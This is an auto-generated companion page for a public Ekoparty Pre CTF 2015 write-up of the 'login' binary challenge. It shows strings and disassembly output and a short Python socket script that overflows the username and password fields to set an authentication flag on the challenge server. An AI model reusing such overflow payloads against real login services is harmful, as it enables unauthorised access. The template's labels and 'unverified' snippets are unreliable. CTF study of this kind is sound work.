# sudhackar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-402E77C97BF6663D`
> Repository: ByteBandits/writeups
> Original path: ekoparty-pre-ctf-2015/pwn/login/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/ekoparty-pre-ctf-2015/pwn/login/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Ekoparty Pre CTF 2015
**Difficulty:** 

## Description

Public ekoparty pre ctf 2015 write-up for sudhackar.

## Concept

Reproduce the documented solution for sudhackar and recover the flag.

## Objective

Reproduce the documented solution for sudhackar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, objdump, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file flag
flag: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=36d90477a8214ae522b46125cf8296e52a3a2d6c, not stripped

./flag
User : AAAA
Password : AAAA
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
strings flag
.
.
flag.txt
User :
Password :

.
.

./flag
User : charly
Password : 
 <REDACTED_SECRET>
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
0x00000000004008d3 :	lea    rax,[rbp-0xd0]
   0x00000000004008da :	add    rax,0x4
   0x00000000004008de :	mov    edx,0x6
   0x00000000004008e3 :	mov    esi,0x400a23
   0x00000000004008e8 :	mov    rdi,rax
   0x00000000004008eb :	call   0x400600 
   0x00000000004008f0 :	test   eax,eax
   0x00000000004008f2 :	jne    0x400945 
   0x00000000004008f4 :	lea    rax,[rbp-0xd0]
   0x00000000004008fb :	add    rax,0x18
   0x00000000004008ff :	mov    edx,0x8
   0x0000000000400904 :	mov    esi,0x400a2a
   0x0000000000400909 :	mov    rdi,rax
   0x000000000040090c :	call   0x400600 
   0x0000000000400911 :	test   eax,eax
   0x0000000000400913 :	jne    0x400945 
   0x0000000000400915 :	mov    edi,0x400a33
   0x000000000040091a :	call   0x400610 
   0x000000000040091f :	mov    eax,DWORD PTR [rbp-0xa8]
   0x0000000000400925 :	cmp    eax,0x1

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
0x000000000040083d :	mov    DWORD PTR [rbp-0xd0],0x11
   0x0000000000400847 :	mov    DWORD PTR [rbp-0xbc],0x10
   0x0000000000400851 :	mov    DWORD PTR [rbp-0xa8],0x0
   0x000000000040085b :	mov    edi,0x400a0f
   0x0000000000400860 :	mov    eax,0x0
   0x0000000000400865 :	call   0x400640 
   0x000000000040086a :	mov    edi,0x0
   0x000000000040086f :	call   0x400690 
   0x0000000000400874 :	mov    eax,DWORD PTR [rbp-0xd0]
   0x000000000040087a :	cdqe   
   0x000000000040087c :	lea    rdx,[rbp-0xd0]
   0x0000000000400883 :	lea    rcx,[rdx+0x4]
   0x0000000000400887 :	mov    rdx,rax
   0x000000000040088a :	mov    rsi,rcx
   0x000000000040088d :	mov    edi,0x0
   0x0000000000400892 :	call   0x400650 
   0x0000000000400897 :	mov    edi,0x400a17
   0x000000000040089c :	mov    eax,0x0
   0x00000000004008a1 :	call   0x400640 
   0x00000000004008a6 :	mov    edi,0x0
   0x00000000004008ab :	call   0x400690 
   0x00000000004008b0 :	mov    eax,DWORD PTR [rbp-0xbc]
   0x00000000004008b6 :	cdqe   
   0

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
Guessed arguments:
arg[0]: 0x0
arg[1]: 0x7fffffffe158 --> 0x0
arg[2]: 0x41 ('A')
arg[3]: 0x7fffffffe158 --> 0x0
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
import socket
s=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('challs.ctf.site',20000))
s.recv(1024)
s.send('charlyAAAAAAAAAAA')
s.recv(1024)
s.send('h4ckTH1sAAAAAAAA\x01\x00')
print s.recv(1024)
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `ekoparty-pre-ctf-2015/pwn/login/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/ekoparty-pre-ctf-2015/pwn/login/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
